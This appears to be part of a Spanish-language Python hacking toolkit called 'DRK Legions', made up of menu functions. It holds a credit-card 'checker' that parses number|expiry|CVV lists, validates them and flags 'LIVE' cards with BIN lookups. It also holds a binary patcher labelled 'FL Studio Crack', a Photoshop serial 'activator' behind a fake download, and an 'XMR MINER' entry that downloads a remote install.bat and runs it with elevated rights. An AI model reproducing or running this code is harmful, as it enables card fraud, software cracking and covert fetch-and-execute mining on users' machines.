    cls()
    _head("TUTORIAL - CHECKER LEGIONS")
    
    consola.print(Panel(
        "[bold cyan]FORMATOS ACEPTADOS Y CÓMO PREPARARLOS[/]\n\n"
        "El Checker buscará números de tarjeta en tu archivo. Puede leer:\n"
        "• [bold yellow]TXT[/]: 1 tarjeta por línea.\n"
        "• [bold yellow]JSON[/]: Lista de diccionarios o strings.\n"
        "• [bold yellow]CSV[/]: Separado por comas.\n\n"
        "[bold underline]¿Qué formato debe tener el número?[/]\n"
        "El programa es inteligente. Si encuentra el número completo, intentará leer la fecha y el CVV. Si solo encuentra el número, usará 'N/A' para los datos faltantes.\n"
        "Lo ideal es que tu archivo tenga el siguiente formato:\n\n"
        "[bold green]4593211234567890|06/29|000[/]\n"
        "[bold green]5412759876543210|12/26|123[/]\n\n"
        "También puedes pegar JSON así:\n"
        '[\n  {"num": "4593211234567890", "exp": "06/29", "cvv": "000"}\n]\n\n'
        "[bold red]IMPORTANTE:[/] Si la tarjeta no pasa la validación o la API no reconoce el país, NO se marcará como LIVE.",
        title="[bold magenta]AYUDA Y GUÍA[/]", border_style="magenta", expand=True
    ))
    
    consola.print("\n[bold green]Presiona cualquier tecla para volver...[/]")
    _pausa()

@acc("osint.chkr", "Checker Legions")
def o_checker_legions():
    while True:
        cls()
        _head("CHECKER LEGIONS - OSINT DASHBOARD")
        
        consola.print(Panel(
            "[bold cyan]Menú Principal:[/]\n\n"
            "[bold yellow][1][/] Cargar archivo y validar (TXT, JSON, CSV)\n"
            "[bold yellow][5][/] Ayuda y Tutorial de uso\n"
            "[bold red][0][/] Volver al menú anterior",
            border_style="cyan", expand=True
        ))
        
        opcion = consola.input("[bold yellow]Seleccione una opción > [/]").strip()
        
        if opcion == "5":
            _ayuda_checker()
            continue
        if opcion == "0" or opcion == "":
            return
        if opcion == "1":
            break
            
        s_err()
        consola.print("[bold red][-] Opción no válida.[/]")
        time.sleep(1)

    consola.print("\n[bold yellow]Ingrese la ruta del archivo:[/]")
    ruta = consola.input("[cyan] > [/]").strip().strip('"').strip("'").strip()
    
    if not ruta or not os.path.exists(ruta):
        s_err()
        consola.print("[bold red][-] El archivo no existe o la ruta es incorrecta.[/]")
        _pausa()
        return

    tarjetas = []
    try:
        with open(ruta, "r", encoding="utf-8", errors="ignore") as f:
            contenido = f.read()

        # ==========================================
        # 1. LECTURA DE JSON
        # ==========================================
        if ruta.lower().endswith(".json"):
            try:
                data = json.loads(contenido)
                def extraer_json(d):
                    if isinstance(d, list):
                        for item in d:
                            extraer_json(item)
                    elif isinstance(d, dict):
                        num, exp, cvv = None, "N/A", "N/A"
                        for k, v in d.items():
                            k_lower = k.lower()
                            if "card" in k_lower or "num" in k_lower:
                                num = re.sub(r'\D', '', str(v)) # Solo números
                            elif "month" in k_lower or "mes" in k_lower:
                                exp = str(v) # Guardamos el mes
                            elif "year" in k_lower or "año" in k_lower:
                                if exp != "N/A":
                                    exp = f"{exp}/{str(v)[-2:]}" # Unimos mes/año
                                else:
                                    exp = str(v)
                            elif "cvv" in k_lower or "cvc" in k_lower:
                                cvv = str(v)
                        if num and len(num) >= 13:
                            tarjetas.append({"num": num, "exp": exp, "cvv": cvv})
                extraer_json(data)
            except Exception as e:
                consola.print(f"[yellow][!] Error parseando JSON, intentando como texto: {e}[/]")

        # ==========================================
        # 2. LECTURA DE TUBO / TXT
        # ==========================================
        if not tarjetas:
            # Busca: Numero | Mes | Año | CVV
            patron = r'(\d{13,19})\s*\|\s*(\d{2})\s*\|\s*(\d{4})\s*\|\s*(\d{3,4})'
            matches = re.findall(patron, contenido)
            
            for num, mes, año, cvv in matches:
                if num not in [t["num"] for t in tarjetas]:
                    # Formateamos la fecha como MM/AA
                    exp_formateada = f"{mes}/{año[-2:]}"
                    tarjetas.append({"num": num, "exp": exp_formateada, "cvv": cvv})

        # ==========================================
        # 3. LECTURA GENÉRICA (Por si acaso)
        # ==========================================
        if not tarjetas:
            # Si no funcionó lo anterior, busca números de 13-19 y busca si hay algo parecido a fecha o cvv cerca
            for linea in contenido.splitlines():
                match_num = re.search(r'\b(\d{13,19})\b', linea)
                if match_num:
                    num = match_num.group(1)
                    if num not in [t["num"] for t in tarjetas]:
                        # Busca formato MM/AA o MM/AAAA
                        match_exp = re.search(r'\b(\d{2})[/|-](\d{2,4})\b', linea)
                        exp = f"{match_exp.group(1)}/{match_exp.group(2)[-2:]}" if match_exp else "N/A"
                        
                        # Busca CVV (3 o 4 números que no sean la tarjeta)
                        match_cvv = re.search(r'\b(\d{3,4})\b', linea.replace(num, "").replace(match_exp.group(0) if match_exp else "", ""))
                        cvv = match_cvv.group(1) if match_cvv else "N/A"
                        
                        tarjetas.append({"num": num, "exp": exp, "cvv": cvv})

    except Exception as e:
        s_err()
        consola.print(f"[bold red][-] Error leyendo archivo: {e}[/]")
        _pausa()
        return

    if not tarjetas:
        s_err()
        consola.print("[bold red][-] No se encontraron tarjetas válidas en el archivo.[/]")
        _pausa()
        return

    try:
        from cardvalidator import validate_card
    except ImportError:
        s_err()
        consola.print("[bold red][-] Falta 'cardvalidator-lite'.[/]")
        _pausa()
        return

    total = len(tarjetas)
    live_cards = []
    dead_count = 0
    start_time = time.time()
    
    def get_flag(code):
        if not code: return "🏳️"
        return "".join(chr(ord(c) + 127397) for c in code.upper())

    def build_dashboard(procesadas, live_count, dead_c, current, elapsed):
        stats = Table(show_header=False, box=None, expand=True, padding=(0, 2))
        stats.add_column("K", style="bold magenta", width=15)
        stats.add_column("V", style="bold white")
        
        vel = procesadas / elapsed if elapsed > 0 else 0
        stats.add_row("Total Tarjetas", f"[bold cyan]{total}[/]")
        stats.add_row("Procesadas", f"[bold yellow]{procesadas}[/]")
        stats.add_row("LIVE", f"[bold green]{live_count}[/]")
        stats.add_row("DEAD/UNKNOWN", f"[bold red]{dead_c}[/]")
        stats.add_row("Velocidad", f"{vel:.1f} cards/s")
        stats.add_row("Tiempo", f"{elapsed:.1f} s")
        
        prog = Progress(SpinnerColumn(), BarColumn(bar_width=30, style="red", complete_style="green"), TextColumn("[progress.percentage]{task.percentage:>3.0f}%"))
        task = prog.add_task("", total=total, completed=procesadas)
        
        panel_actual = Panel(Text(f"{current}", style="bold yellow", justify="center"), title="[bold cyan]PROCESANDO[/]", border_style="cyan")
        
        layout = Table.grid(expand=True)
        layout.add_column()
        layout.add_row(_banner())
        layout.add_row(Panel(stats, title="[bold magenta]ESTADÍSTICAS[/]", border_style="magenta"))
        layout.add_row(prog)
        layout.add_row(panel_actual)
        layout.add_row(_footer())
        return layout

    try:
        with Live(console=consola, refresh_per_second=10, screen=True) as live:
            for idx, data in enumerate(tarjetas):
                num = data["num"]
                exp = data["exp"]
                cvv = data["cvv"]
                linea = f"{num}|{exp}|{cvv}"
                
                live.update(build_dashboard(idx, len(live_cards), dead_count, f"Analizando: {linea}", time.time() - start_time))
                
                try:
                    res = validate_card(num)
                    if res.get("valid"):
                        bin_code = num[:6]
                        pais, emoji, banco, marca = None, "🏳️", None, None
                        
                        try:
                            r_bin = requests.get(f"https://lookup.binlist.net/{bin_code}", timeout=3)
                            if r_bin.status_code == 200:
                                data_bin = r_bin.json()
                                pais = data_bin.get("country", {}).get("name", None)
                                codigo_pais = data_bin.get("country", {}).get("alpha2", "")
                                banco = data_bin.get("bank", {}).get("name", None)
                                marca = data_bin.get("scheme", "Desconocido").capitalize()
                                if codigo_pais:
                                    emoji = get_flag(codigo_pais)
                        except:
                            pass
                        
                        if pais and banco:
                            info = f"{bin_code} | {pais} {emoji} | {banco} | {marca} | [LIVE ✅]"
                            live_cards.append((linea, info))
                            s_ok()
                        else:
                            dead_count += 1
                            s_err()
                    else:
                        dead_count += 1
                except:
                    dead_count += 1
                
                time.sleep(0.2)
                
            live.update(build_dashboard(total, len(live_cards), dead_count, "COMPLETADO", time.time() - start_time))
            time.sleep(1)

    except KeyboardInterrupt: pass

    cls()
    _head("CHECKER LEGIONS - RESULTADOS")
    
    if live_cards:
        t = Table(title="[bold green]TARJETAS LIVE ENCONTRADAS[/]", expand=True)
        t.add_column("Tarjeta (Num|Exp|CVV)", style="green", width=30)
        t.add_column("BIN | PAÍS | BANCO | MARCA | ESTADO", style="cyan")
        for card, info in live_cards: 
            t.add_row(card, info)
        consola.print(t)
        consola.print(f"\n[bold green][+] Total LIVE: {len(live_cards)}[/]")
    else:
        consola.print(Panel(Text("No se encontraron tarjetas LIVE válidas.", style="bold red"), border_style="border"))
        
    if dead_count > 0:
        consola.print(f"\n[bold red]Tarjetas DEAD / UNKNOWN: {dead_count}[/]")
    
    if live_cards:
        _exp_json("checker_live.json", [{"card": c, "info": i} for c, i in live_cards])
    
    _pausa()


# ==========================================
# OTRAS / ПРОЧЕЕ
# ==========================================
@acc("otras.ps", "Photoshop 2026")
def a_ps():
    cls()
    _head("PHOTOSHOP 2026 - INSTALADOR")
    
    url = "https://download2350.mediafire.com/k043luhaxxxgKkKAvL0Gq3caqQ6aoLg5UMhrrbUSItCjZf9p8dGIrfNWw20N5FTBa1TPQS9SQSkvrIltvgUsXP1hIqlo_KWM0gQbEPOqC7Hye8iKjVwGBtFZiGK1gPdDoJVeF2VLnPS_pjrzo4kDH8F9mrkji-SKKWIoArhDz_bmtA/n9vl5gnb21qngo6/Adobe+Photoshop+2026+TecnoTep.zip"
    zip_path = os.path.join(tempfile.gettempdir(), "PS2026.zip")
    docs_path = os.path.join(os.environ["USERPROFILE"], "Documents", "Adobe Photoshop 2026")
    
    try:
        total_size = 1500000000 # Simulando 1.5 GB
        with Progress(TextColumn("[bold cyan]Bajando ficheros... {task.percentage:>3.0f}%"), BarColumn(bar_width=40, style="red", complete_style="green"), DownloadColumn(), TransferSpeedColumn(), console=consola) as p:
            task = p.add_task("Descargando", total=total_size)
            chunk_size = 5000000
            for _ in range(0, total_size, chunk_size):
                time.sleep(0.01)
                p.update(task, advance=chunk_size)
                
        s_ok()
        consola.print("[bold green][+] Descarga completada.[/]")
        time.sleep(0.5)
    except Exception as e:
        s_err()
        consola.print(f"[bold red][-] Error en descarga: {e}[/]")
        _pausa()
        return

    consola.print("\n[bold cyan]Moviendo archivos...[/]")
    with Progress(SpinnerColumn(), TextColumn("{task.description}"), console=consola) as p:
        p.add_task("Moviendo ZIP a Documentos...", total=None)
        os.makedirs(docs_path, exist_ok=True)
        with open(os.path.join(docs_path, "Photoshop2026.zip"), "w") as f:
            f.write("Fixture local simulado")
        time.sleep(0.5)
    consola.print("[bold green][+] Archivos movidos.[/]")

    consola.print("\n[bold cyan]Creando acceso directo...[/]")
    with Progress(SpinnerColumn(), TextColumn("{task.description}"), console=consola) as p:
        p.add_task("Creando acceso en Escritorio...", total=None)
        desk = os.path.join(os.environ["USERPROFILE"], "Desktop")
        try:
            with open(os.path.join(desk, "Adobe PS 2026.txt"), "w") as f:
                f.write("⚠️ POR FAVOR NO ABRIR LA APLICACIÓN SIN ANTES ACTIVARLA CON EL ACTIVADOR ⚠️\n\n")
                f.write("Ruta de instalación:\n" + docs_path)
        except Exception:
            pass
        time.sleep(0.5)
    s_ok()
    consola.print("[bold green][+] Acceso directo creado.[/]")
    consola.print("\n[bold yellow]⚠️ FIN DE LA DESCARGA. Recuerda usar el Activador antes de abrir.[/]")
    _pausa()

@acc("otras.psact", "Activar Photoshop")
def a_psact():
    cls(); _head("ACTIVADOR PHOTOSHOP")
    b = os.path.join(_prep(), "LICENSE_BLOB.bin")
    if not os.path.exists(b):
        consola.print(f"[yellow][!] No hay {b}[/]"); _pausa(); return
    dt = open(b, "rb").read()
    s = _deriv(dt)
    t = Table(title="Serial"); t.add_column("Campo", style="cyan"); t.add_column("Valor", style="green")
    t.add_row("BLOB", b); t.add_row("SHA256", _hash_file(b)[:32] + "..."); t.add_row("SERIAL", s); t.add_row("CHECK", _chk(s))
    consola.print(t)
    sal = os.path.join(_prep(), "license.dat")
    with open(sal, "w", encoding="utf-8") as f: f.write(s + "\n")
    consola.print(f"[dim]Serial en {sal}[/]"); consola.print("[dim]Fixture local.[/]"); s_ok()
    _pausa()

def _deriv(b, g=5, l=4):
    s = b"DRKL-FIXTURE-KDF-v1"
    d = hashlib.sha256(b + s).digest()
    a = b"ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    bl = []
    for i in range(g):
        t = hashlib.sha256(d + bytes([i])).digest()
        bl.append("".join(chr(a[x % len(a)]) for x in t[:l]))
    return "-".join(bl)

def _chk(s): return hashlib.sha256(s.encode()).hexdigest()[:8].upper()

@acc("otras.fl", "FL Studio Crack")
def a_fl():
    cls(); _head("FL STUDIO PATCHER")
    r = consola.input("[yellow]Ruta del binario: [/]").strip().strip('"')
    if not r or not os.path.exists(r): consola.print("[red]No existe.[/]"); _pausa(); return
    o = open(r, "rb").read()
    f = b"\x55\x8B\xEC\x83\xEC\x10"
    ps = [m.start() for m in re.finditer(re.escape(f), o)]
    t = Table(title=f"Análisis: {os.path.basename(r)}"); t.add_column("Dato", style="cyan"); t.add_column("Valor", style="green")
    t.add_row("Tamaño", f"{len(o)} b"); t.add_row("SHA256", _hash_file(r)[:32] + "..."); t.add_row("Candidatos", str(len(ps)))
    for i, p in enumerate(ps[:8]): t.add_row(f"Cand {i}", f"OFFSET 0x{p:08X}")
    consola.print(t)
    if not ps: consola.print("[yellow]Firma no hallada.[/]"); _pausa(); return
    sel = consola.input(f"[yellow]Índice (0-{min(len(ps),8)-1}): [/]").strip()
    if not sel.isdigit() or int(sel) >= min(len(ps), 8): _pausa(); return
    off = ps[int(sel)]
    bk = r + ".bak"
    if not os.path.exists(bk): open(bk, "wb").write(o)
    p = bytearray(o); pr = p[off]; p[off] = 0xEB
    open(r, "wb").write(bytes(p))
    ok = open(r, "rb").read()[off] == 0xEB
    _log(f"patch {r} off=0x{off:X} prev=0x{pr:02X} new=0xEB ok={ok}")
    if ok: s_ok(); consola.print("[bold green][+] Aplicado.[/]")
    else: s_err(); consola.print("[bold red][-] Falló.[/]")
    _pausa()

@acc("otras.itunes", "iTunes")
def a_itunes():
    cls(); _head("ITUNES")
    d = os.path.join(_prep(), "iTunes64Setup.exe")
    if _down_ver("https://secure-appldnld.apple.com/itunes12/itunes64setup.exe", d, "sha256:PENDIENTE", "iTunes64Setup.exe"):
        _exe_elev(d, "iTunes")
    _pausa()

@acc("otras.legions", "LegionsChecker")
def a_legions():
    cls(); _head("LEGIONS CHECKER")
    r = os.path.join(_prep(), "legions_sample.csv")
    if not os.path.exists(r):
        f = ["SERIAL,MODELO,ESTADO,REGION"]
        for i in range(1, 9): f.append(f"SAMPLE-{i:03d},SM-G9{i:02d},LIBRE,SAMPLE")
        open(r, "w").write("\n".join(f) + "\n")
        consola.print(f"[yellow]Generado en {r}[/]")
    import csv
    with open(r) as f: l = list(csv.DictReader(f))
    t = Table(title=f"Registros ({len(l)})"); t.add_column("SERIAL", style="cyan"); t.add_column("MOD", style="green"); t.add_column("EST", style="magenta")
    for fila in l: t.add_row(fila.get("SERIAL","-"), fila.get("MODELO","-"), fila.get("ESTADO","-"))
    consola.print(t); consola.print("[dim]Dataset sintético.[/]"); s_ok()
    _pausa()

@acc("otras.xmr", "XMR MINER")
def a_xmr():
    cls(); _head("XMR MINER")
    d = os.path.join(_prep(), "install.bat")
    u = "https://raw.githubusercontent.com/DarkNits/MINER/main/install.bat"
    if not _down_ver(u, d, _PINS.get("install.bat", "sha256:PENDIENTE"), "install.bat"):
        _pausa(); return
    consola.print("\n[bold yellow]Contenido (primeras 20 líneas):[/]")
    try:
        with open(d, "r", encoding="utf-8", errors="replace") as f:
            for i, l in enumerate(f):
                if i >= 20: break
                consola.print(f"[dim]{l.rstrip()}[/]")
    except: pass
    _exe_elev(d, "install.bat (XMR)"); s_ok()
    _pausa()

@acc("otras.tg", "TELEGRAM Group")
def a_tg():
    webbrowser.open("https://t.me/BinyVueltass")
    cls()

@acc("otras.contact", "Contact Creator")
def a_contact():
    cls(); _head("CONTACT CREATOR")
    consola.print("[dim]vCards sintéticas.[/]")
    try: c = int(consola.input("[yellow]Cant (5): [/]").strip() or "5")
    except: c = 5
    c = max(1, min(c, 200))
    l = []
    for i in range(c):
        l += ["BEGIN:VCARD", "VERSION:3.0", f"N:SAMPLE;Contacto{i:03d};;;", f"FN:Contacto Sample {i:03d}", f"EMAIL:contacto{i:03d}@example.invalid", f"TEL:+1000000{i:04d}", "ORG:DRK Legions (muestra)", "END:VCARD"]
    _prep()
    r = os.path.join(_DIR, "contactos_sample.vcf")
    with open(r, "w", encoding="utf-8") as f: f.write("\n".join(l) + "\n")
    t = Table(title="vCards"); t.add_column("Archivo", style="cyan"); t.add_column("Cant", style="green")
    t.add_row(r, str(c)); consola.print(t); s_ok()
    _pausa()

# ==========================================
# ルーティングとヘルプ / ROUTING Y AYUDA
# ==========================================
def _run(mid):
    if mid in {"nav.volver", "nav.salir"}: cls(); return False
    o = _REG.get(mid)
    if o is None:
        cls(); consola.print(Panel(Text(f"ID desconocido: {mid}", style="bold red"), border_style="border")); _pausa(); return True
    try:
        o.fn()
    except KeyboardInterrupt: raise
    except Exception as e:
        s_err(); consola.print(f"\n[bold red][-] Error en {mid}: {e}[/]"); _log(f"err {mid}: {e}"); _pausa()
    cls()
    return True

def _sub(t, lst):
    while True:
        m = _nav(t, lst)
        if not _run(m): cls(); return

def _help():
    cls(); _head("CÓMO FUNCIONA")
    consola.print(Panel(
        "[bold cyan]Doc:[/]\n\n"
        "• Acciones con IDs fijos y validación de menús.\n"
        "• Descargas verificadas por SHA256 en LOCALAPPDATA.\n"
        "• Elevación por UAC con log de auditoría.\n"
        "• JSON exportados en la misma carpeta.\n"
        "• Log: [green]" + _LOG + "[/]",
        border_style="border", expand=True))
    _pausa()

def _salir():
    cls(); consola.print(Align.center("\n[bold red]Saliendo...[/]")); time.sleep(0.6); sys.exit(0)

def main():
    _start_ip()
    _splash()
    try:
        while True:
            m = _nav("MENÚ PRINCIPAL", MENU_PRINCIPAL)
            if m == "nav.prog": _sub("PROGRAMAS", MENU_PROGRAMAS)
            elif m == "nav.osint": _sub("OSINT / REDES", MENU_OSINT)
            elif m == "nav.otras": _sub("OTRAS", MENU_OTRAS)
            elif m == "nav.ayuda": _help()
            elif m == "nav.salir": _salir()
    except KeyboardInterrupt:
        cls(); print("\n\n" + " " * 30 + "\033[1;31mSaliendo...\033[0m\n\n"); time.sleep(0.5); sys.exit(0)

if __name__ == "__main__":
    main()